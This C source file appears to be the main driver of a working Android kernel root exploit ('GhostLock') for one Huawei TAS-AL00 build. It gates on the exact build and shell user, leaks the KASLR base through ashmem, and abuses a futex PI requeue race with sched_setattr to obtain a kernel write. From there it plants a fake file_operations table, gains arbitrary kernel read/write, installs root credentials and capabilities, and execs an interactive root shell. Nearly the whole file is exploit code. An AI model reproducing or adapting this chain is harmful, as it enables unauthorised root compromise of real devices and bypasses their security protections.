/* Exact TAS-AL00 103.0.0.305C00 GhostLock root chain.
 *
 * This binary intentionally refuses every other build/fingerprint/domain.
 * It derives the current boot KASLR base, ashmem_area and target policy SID at
 * runtime, then consumes the historically proven stale waiter twice.  The
 * first Path-A write installs temporary capability/bounding bits; the second
 * Path-B write installs a private task_security_struct.  UID/GID changes still
 * go through normal commit_creds, including Huawei HKIP bookkeeping.
 */
#define _GNU_SOURCE
#include "ashmem_seed.h"
#include "capture.h"
#include "oq_staging.h"
#include "perf_leak.h"
#include "sid_leak.h"
#include "target.h"
#include "w_reuse.h"

#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SYS_sched_setattr
#define SYS_sched_setattr 274
#endif

#define FUTEX_WAKE_PRIVATE_LOCAL (1 | 128)
#define FUTEX_CMP_REQUEUE_PI_PRIVATE_LOCAL (12 | 128)
#define FUTEX_WAITERS_BIT_LOCAL 0x80000000U
#define FUTEX_TID_MASK_LOCAL 0x3fffffffU

struct sched_attr_local {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static const char process_name[16] = "GL305ROOT305";
static uint32_t source_word;
static _Atomic uint32_t target_word, chain_word;
static struct w_reuse_context wctx;
static struct oq_context oq;

static __attribute__((noreturn)) void park_forever(void) {
    const struct timespec nap = {.tv_sec = 3600, .tv_nsec = 0};
    for (;;) (void)nanosleep(&nap, NULL);
}

static void nap_1ms(void) {
    const struct timespec nap = {.tv_sec = 0, .tv_nsec = 1000000};
    (void)nanosleep(&nap, NULL);
}

static int property(const char *key, char *out, size_t capacity) {
    if (!key || !out || capacity < 2) return -1;
    int pipes[2];
    if (pipe2(pipes, O_CLOEXEC)) return -1;
    pid_t child = fork();
    if (child < 0) {
        close(pipes[0]);
        close(pipes[1]);
        return -1;
    }
    if (child == 0) {
        if (dup2(pipes[1], STDOUT_FILENO) < 0) _exit(127);
        close(pipes[0]);
        close(pipes[1]);
        char *const args[] = {(char *)"/system/bin/getprop", (char *)key,
                              NULL};
        char *const env[] = {(char *)"PATH=/system/bin", NULL};
        execve(args[0], args, env);
        _exit(127);
    }
    close(pipes[1]);
    size_t used = 0;
    int complete = 0, bad = 0;
    for (;;) {
        char ch = 0;
        ssize_t got = read(pipes[0], &ch, 1);
        if (got == 0) break;
        if (got < 0) {
            if (errno == EINTR) continue;
            bad = 1;
            break;
        }
        if (ch == '\n') {
            complete = 1;
            break;
        }
        if (used + 1 >= capacity) {
            bad = 1;
            break;
        }
        out[used++] = ch;
    }
    out[used] = 0;
    close(pipes[0]);
    int status = 0;
    while (waitpid(child, &status, 0) < 0)
        if (errno != EINTR) return -1;
    return complete && !bad && WIFEXITED(status) && WEXITSTATUS(status) == 0
               ? 0 : -1;
}

static int read_domain(char *out, size_t capacity) {
    if (!out || capacity < 2) return -1;
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t got = read(fd, out, capacity - 1);
    int saved = errno;
    close(fd);
    errno = saved;
    if (got <= 0 || (size_t)got >= capacity) return -1;
    out[got] = 0;
    out[strcspn(out, "\r\n")] = 0;
    return 0;
}

static int exact_target_preflight(void) {
    char build[128] = {0}, fingerprint[256] = {0}, domain[96] = {0};
    if (property("ro.build.version.incremental", build, sizeof(build)) ||
        property("ro.build.fingerprint", fingerprint,
                 sizeof(fingerprint)) ||
        read_domain(domain, sizeof(domain)) ||
        strcmp(build, TAS305_BUILD) ||
        strcmp(fingerprint, TAS305_FINGERPRINT) ||
        strcmp(domain, "u:r:shell:s0") || getuid() != 2000 ||
        geteuid() != 2000 || getgid() != 2000 || getegid() != 2000) {
        fprintf(stderr, "TARGET_GATE refused build=%s fingerprint=%s "
                        "domain=%s uid=%u gid=%u\n",
                build, fingerprint, domain, getuid(), getgid());
        return -1;
    }
    printf("TARGET_GATE exact build=%s domain=%s uid=%u gid=%u\n",
           build, domain, getuid(), getgid());
    return 0;
}

static int wait_exact(const _Atomic int *state, int wanted, unsigned ms) {
    if (oq_wait_state(state, wanted, ms) != 0) return -1;
    return atomic_load_explicit(state, memory_order_acquire) == wanted ? 0 : -1;
}

static int wait_word_owner_waiters(const _Atomic uint32_t *word,
                                   pid_t owner_tid, unsigned ms) {
    for (unsigned i = 0; i < ms; i++) {
        uint32_t value = atomic_load_explicit(word, memory_order_acquire);
        if ((value & (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
            (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)owner_tid)) return 0;
        nap_1ms();
    }
    return -1;
}

static void print_oq(const char *phase, const struct oq_observation *s) {
    printf("OQ_SURFACE phase=%s internal_phase=%d O_state=%d Q_state=%d "
           "L1=0x%08x L2=0x%08x W=%d/%c/prio%ld/nice%ld/pol%d "
           "O=%d/%c/prio%ld/nice%ld/pol%d "
           "Q=%d/%c/prio%ld/nice%ld/pol%d observable=%d\n",
           phase, s->phase, s->owner_state, s->queue_state,
           s->l1_word, s->l2_word,
           s->w.tid, s->w.state, s->w.proc_priority, s->w.proc_nice,
           s->w.policy, s->o.tid, s->o.state, s->o.proc_priority,
           s->o.proc_nice, s->o.policy, s->q.tid, s->q.state,
           s->q.proc_priority, s->q.proc_nice, s->q.policy,
           s->observable_preconditions);
}

static int wait_q_blocked(unsigned ms) {
    for (unsigned i = 0; i < ms; i++) {
        if (atomic_load_explicit(&oq.q_state, memory_order_acquire) !=
            OQ_QUEUE_ENTERED_L2) return -1;
        struct oq_observation s;
        if (oq_observe(&oq, &s) == 0 &&
            (s.q.state == 'S' || s.q.state == 'D') &&
            (s.l2_word & (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
                (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)s.o.tid)) {
            print_oq("Q_blocked_L2", &s);
            return 0;
        }
        nap_1ms();
    }
    return -1;
}

static int wait_oq_chain_surface(unsigned ms) {
    for (unsigned i = 0; i < ms; i++) {
        struct oq_observation s;
        if (oq_observe(&oq, &s) == 0 && s.observable_preconditions &&
            atomic_load_explicit(&oq.o_state, memory_order_acquire) ==
                OQ_OWNER_ENTERED_L1 &&
            atomic_load_explicit(&oq.q_state, memory_order_acquire) ==
                OQ_QUEUE_ENTERED_L2) {
            print_oq("OQ_chain_ready", &s);
            return 0;
        }
        nap_1ms();
    }
    return -1;
}

static int wait_w_sleep(int expected_stage, unsigned ms,
                        struct oq_observation *out) {
    for (unsigned i = 0; i < ms; i++) {
        if (atomic_load_explicit(&wctx.stage, memory_order_acquire) !=
            expected_stage) return -1;
        struct oq_observation s;
        if (oq_observe(&oq, &s) == 0 &&
            (s.w.state == 'S' || s.w.state == 'D') &&
            atomic_load_explicit(&wctx.stage, memory_order_acquire) ==
                expected_stage) {
            *out = s;
            return 0;
        }
        nap_1ms();
    }
    return -1;
}

static int post_requeue_chain_ok(const struct oq_observation *s) {
    pid_t o_tid = atomic_load_explicit(&oq.o_tid, memory_order_acquire);
    pid_t q_tid = atomic_load_explicit(&oq.q_tid, memory_order_acquire);
    return s->phase == OQ_PHASE_REQUEUE_STARTED &&
           s->owner_state == OQ_OWNER_ENTERED_L1 &&
           s->queue_state == OQ_QUEUE_ENTERED_L2 &&
           s->o_l2_held == 1 && s->o_l1_held == 0 &&
           s->q_l2_held == 0 && !s->owner_errno && !s->queue_errno &&
           s->w.tid == wctx.tid && s->o.tid == o_tid &&
           s->q.tid == q_tid &&
           (s->o.state == 'S' || s->o.state == 'D') &&
           (s->q.state == 'S' || s->q.state == 'D') &&
           s->w.cpuset_root && s->o.cpuset_root && s->q.cpuset_root &&
           (s->l1_word & (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
               (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)wctx.tid) &&
           (s->l2_word & (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
               (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)o_tid);
}

struct cap_words {
    uint32_t effective, permitted, inheritable;
};

struct cap_header {
    uint32_t version;
    int32_t pid;
};

static int current_caps(uint64_t *effective, uint64_t *permitted,
                        uint64_t *inheritable) {
    struct cap_header header = {.version = 0x20080522U, .pid = 0};
    struct cap_words data[2] = {{0}};
    if (syscall(SYS_capget, &header, data) != 0) return -1;
    *effective = ((uint64_t)data[1].effective << 32) | data[0].effective;
    *permitted = ((uint64_t)data[1].permitted << 32) | data[0].permitted;
    *inheritable = ((uint64_t)data[1].inheritable << 32) |
                   data[0].inheritable;
    return 0;
}

static int current_bounding(uint64_t *mask, unsigned *last_cap) {
    if (!mask || !last_cap) return -1;
    *mask = 0;
    *last_cap = 0;
    for (unsigned cap = 0; cap < 64U; cap++) {
        errno = 0;
        long present = prctl(PR_CAPBSET_READ, cap, 0, 0, 0);
        if (present < 0) {
            if (errno == EINVAL && cap > 0) {
                *last_cap = cap - 1U;
                return 0;
            }
            return -1;
        }
        if (present > 1) return -1;
        if (present) *mask |= 1ULL << cap;
    }
    *last_cap = 63;
    return 0;
}

static int current_ids(uid_t uid[3], gid_t gid[3]) {
    return syscall(SYS_getresuid, &uid[0], &uid[1], &uid[2]) == 0 &&
           syscall(SYS_getresgid, &gid[0], &gid[1], &gid[2]) == 0
               ? 0 : -1;
}

static int wait_w_cleanup(unsigned ms) {
    for (unsigned i = 0; i < ms; i++) {
        int stage = atomic_load_explicit(&wctx.stage, memory_order_acquire);
        uint32_t l1 = atomic_load_explicit(&chain_word, memory_order_acquire);
        if ((stage == W_REUSE_CLEAN_EXIT || stage == W_REUSE_ERROR) && !l1)
            return 0;
        nap_1ms();
    }
    return -1;
}

static int abort_before_requeue(const char *reason, pthread_t wt, int have_w,
                                pthread_t ot, int have_o, pthread_t qt,
                                int have_q, int have_oq) {
    printf("PRE_REQUEUE_ABORT reason=%s\n", reason);
    if (have_oq && oq_abort_pre_requeue(&oq) != 0) park_forever();
    if (have_w) {
        atomic_store_explicit(&wctx.abort_pre_requeue, 1,
                              memory_order_release);
        (void)syscall(SYS_futex, &source_word, FUTEX_WAKE_PRIVATE_LOCAL,
                      INT_MAX, NULL, NULL, 0);
        if (wait_w_cleanup(7000) != 0 || pthread_join(wt, NULL) != 0)
            park_forever();
    }
    if (have_oq && oq_wait_cleanup(&oq, 7000) != 0) park_forever();
    if ((have_o && pthread_join(ot, NULL) != 0) ||
        (have_q && pthread_join(qt, NULL) != 0)) park_forever();
    puts("PRE_REQUEUE_ABORT clean");
    return 1;
}

static int consume_first_write(const struct taskcred_snapshot *tc,
                               uint64_t parent_color,
                               uint64_t right_child) {
    wctx.source_word = &source_word;
    wctx.target_pi_word = (uint32_t *)(void *)&target_word;
    wctx.chain_pi_word = (uint32_t *)(void *)&chain_word;
    wctx.main_task = tc->task;
    wctx.parent_value = parent_color;
    wctx.right_value = right_child;
    wctx.left_value = 0;

    pthread_t wt = 0, ot = 0, qt = 0;
    int have_w = 0, have_o = 0, have_q = 0, have_oq = 0;
    if (pthread_create(&wt, NULL, w_reuse_thread, &wctx) != 0) return -1;
    have_w = 1;
    if (wait_exact(&wctx.stage, W_REUSE_CALIBRATED, 20000) != 0)
        return abort_before_requeue("W_calibration", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    if (oq_init(&oq, &chain_word, &target_word, wctx.tid, 15000) != 0)
        return abort_before_requeue("oq_init", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    have_oq = 1;
    atomic_store_explicit(&wctx.go_chain_lock, 1, memory_order_release);
    if (wait_exact(&wctx.stage, W_REUSE_CHAIN_HELD, 2000) != 0)
        return abort_before_requeue("W_L1_lock", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    if (pthread_create(&ot, NULL, oq_owner_thread, &oq) != 0)
        return abort_before_requeue("O_create", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    have_o = 1;
    if (wait_exact(&oq.o_state, OQ_OWNER_READY, 2000) != 0)
        return abort_before_requeue("O_ready", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    atomic_store_explicit(&oq.go_o_lock, 1, memory_order_release);
    if (wait_exact(&oq.o_state, OQ_OWNER_HOLDS_L2, 2000) != 0 ||
        (atomic_load_explicit(&target_word, memory_order_acquire) &
         FUTEX_TID_MASK_LOCAL) !=
            (uint32_t)atomic_load_explicit(&oq.o_tid, memory_order_acquire))
        return abort_before_requeue("O_L2_lock", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    if (pthread_create(&qt, NULL, oq_queue_thread, &oq) != 0)
        return abort_before_requeue("Q_create", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    have_q = 1;
    if (wait_exact(&oq.q_state, OQ_QUEUE_READY, 2000) != 0)
        return abort_before_requeue("Q_ready", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    atomic_store_explicit(&oq.go_q_lock, 1, memory_order_release);
    if (wait_exact(&oq.q_state, OQ_QUEUE_ENTERED_L2, 2000) != 0 ||
        wait_word_owner_waiters(&target_word,
            atomic_load_explicit(&oq.o_tid, memory_order_acquire), 1000) ||
        wait_q_blocked(1000))
        return abort_before_requeue("Q_L2_queue", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    atomic_store_explicit(&oq.go_o_chain, 1, memory_order_release);
    if (wait_exact(&oq.o_state, OQ_OWNER_ENTERED_L1, 2000) != 0 ||
        wait_word_owner_waiters(&chain_word, wctx.tid, 1000) ||
        wait_oq_chain_surface(1000))
        return abort_before_requeue("O_L1_queue", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    atomic_store_explicit(&wctx.go_source_wait, 1, memory_order_release);
    if (wait_exact(&wctx.stage, W_REUSE_WAIT_ENTER, 1000) != 0)
        return abort_before_requeue("W_source_enter", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    struct oq_observation before_wait = {0};
    if (wait_w_sleep(W_REUSE_WAIT_ENTER, 500, &before_wait) ||
        !before_wait.observable_preconditions)
        return abort_before_requeue("W_source_sleep", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    print_oq("before_requeue", &before_wait);
    if (oq_mark_requeue_started(&oq) != 0)
        return abort_before_requeue("requeue_phase_race", wt, have_w, ot,
                                   have_o, qt, have_q, have_oq);

    int edeaddlk = 0;
    for (unsigned attempt = 1; attempt <= 30; attempt++) {
        errno = 0;
        long result = syscall(SYS_futex, &source_word,
                              FUTEX_CMP_REQUEUE_PI_PRIVATE_LOCAL, 1, 1,
                              (uint32_t *)(void *)&target_word, 0);
        int saved_errno = errno;
        printf("REQUEUE attempt=%u ret=%ld errno=%d\n",
               attempt, result, saved_errno);
        if (result == -1 && saved_errno == EDEADLK) {
            edeaddlk = 1;
            break;
        }
        if (result != 0 || saved_errno != 0) break;
        const struct timespec pause = {.tv_sec = 0, .tv_nsec = 2000000};
        (void)nanosleep(&pause, NULL);
    }
    if (!edeaddlk) park_forever();
    if (wait_exact(&wctx.stage, W_REUSE_WAIT_RETURN, 3500) != 0 ||
        wctx.wait_return != -1 || wctx.wait_errno != ETIMEDOUT)
        park_forever();

    atomic_store_explicit(&wctx.go_reuse_select, 1, memory_order_release);
    if (wait_exact(&wctx.stage, W_REUSE_SELECT_ENTER, 1000) != 0)
        park_forever();
    struct oq_observation before_select = {0};
    if (wait_w_sleep(W_REUSE_SELECT_ENTER, 250, &before_select) ||
        before_select.w.proc_priority != 20 ||
        before_select.w.proc_nice != 0)
        park_forever();
    print_oq("before_sched_consumer", &before_select);

    struct sched_attr_local attr = {
        .size = sizeof(attr), .sched_policy = SCHED_BATCH, .sched_nice = 10
    };
    errno = 0;
    long sched_result = syscall(SYS_sched_setattr, wctx.tid, &attr, 0);
    int sched_errno = errno;
    if (wait_exact(&wctx.stage, W_REUSE_SELECT_RETURN, 2500) != 0)
        park_forever();
    printf("CONSUMER sched_ret=%ld sched_errno=%d select_ret=%ld "
           "select_errno=%d read=%llu/%llu/%llu/%llu/%llu\n",
           sched_result, sched_errno, wctx.select_return, wctx.select_errno,
           (unsigned long long)wctx.select_read_words[0],
           (unsigned long long)wctx.select_read_words[1],
           (unsigned long long)wctx.select_read_words[2],
           (unsigned long long)wctx.select_read_words[3],
           (unsigned long long)wctx.select_read_words[4]);
    if (sched_result != 0 || wctx.select_return != 0 ||
        wctx.select_read_words[0] != 130 || wctx.select_read_words[1] ||
        wctx.select_read_words[2] || wctx.select_read_words[3] ||
        wctx.select_read_words[4])
        park_forever();
    puts("GHOSTLOCK_FIRST path=A write_dispatched=1");
    return 0;
}

static __attribute__((noreturn)) void exec_root_shell(void) {
    char *const argv[] = {(char *)"/system/bin/sh", (char *)"-i", NULL};
    char *const envp[] = {
        (char *)"PATH=/system/bin:/system/xbin:/vendor/bin:/product/bin",
        (char *)"HOME=/data/local/tmp", (char *)"TERM=xterm-256color", NULL
    };
    execve(argv[0], argv, envp);
    perror("execve_root_shell");
    park_forever();
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (prctl(PR_SET_NAME, process_name, 0, 0, 0) ||
        exact_target_preflight())
        return 2;

    char ashmem_path[256] = {0};
    int holder_fd = open_ashmem_device(ashmem_path);
    if (holder_fd < 0) {
        perror("open_ashmem_holder");
        return 1;
    }
    struct ashmem_perf_leak first = {0}, second = {0};
    if (leak_ashmem_area_and_text(holder_fd, &first) ||
        leak_ashmem_area_and_text(holder_fd, &second) ||
        first.text_base != second.text_base || first.area != second.area ||
        first.fake_fops != second.fake_fops ||
        !tas305_kernel_ptr(first.text_base) || (first.text_base & 0xfff) ||
        !tas305_kernel_ptr(first.area) || !tas305_kernel_ptr(first.fake_fops)) {
        puts("KASLR_AREA_GATE disagreement");
        close(holder_fd);
        return 1;
    }
    g_text_base = first.text_base;
    uint64_t write_target = kaddr(OFF_ASHMEM_MISC_FOPS);
    printf("RUNTIME_BIND ashmem=%s text=0x%016llx area=0x%016llx "
           "fake_fops=0x%016llx target=0x%016llx\n",
           ashmem_path, (unsigned long long)g_text_base,
           (unsigned long long)first.area,
           (unsigned long long)first.fake_fops,
           (unsigned long long)write_target);
    if (install_fake_fops_blob(holder_fd, first.fake_fops)) {
        puts("FAKE_FOPS preparation_failed");
        close(holder_fd);
        return 1;
    }

    struct taskcred_snapshot tc = {0};
    if (capture_taskcred(&tc) || tc.tid != getpid() ||
        tc.cred != tc.real_cred || tc.cap_effective_baseline != 0 ||
        !tas305_kernel_ptr(tc.task) || !tas305_kernel_ptr(tc.cred)) {
        puts("TASKCRED_GATE inconclusive");
        close(holder_fd);
        return 1;
    }
    if (consume_ghostlock_write(&tc, first.fake_fops, write_target)) {
        close(holder_fd);
        return 1;
    }

    int bridge_fd = -1;
    for (unsigned attempt = 1; attempt <= 3; attempt++) {
        if (bridge_open_and_prove(first.fake_fops, write_target,
                                  &bridge_fd) == 0)
            break;
        printf("ARW_PROOF retry=%u\n", attempt);
    }
    if (bridge_fd < 0) {
        puts("ARW_PROOF unavailable; preserving fake table and parking");
        park_forever();
    }

    int root_result = install_usable_root(bridge_fd, tc.task);
    if (root_result != ROOT_TAIL_OK) {
        printf("ROOT_RESULT failed=%d restoring_global\n", root_result);
        if (bridge_restore_global(bridge_fd) == 0) {
            close(bridge_fd);
            close(holder_fd);
        }
        park_forever();
    }
    if (bridge_restore_global(bridge_fd) != 0) {
        puts("ROOT_RESULT global_restore_failed; parking_with_holder_alive");
        park_forever();
    }
    close(bridge_fd);
    close(holder_fd);
    puts("ROOT_RESULT uid0_gid0_caps_ready ashmem_restored exec_shell");
    exec_root_shell();
}
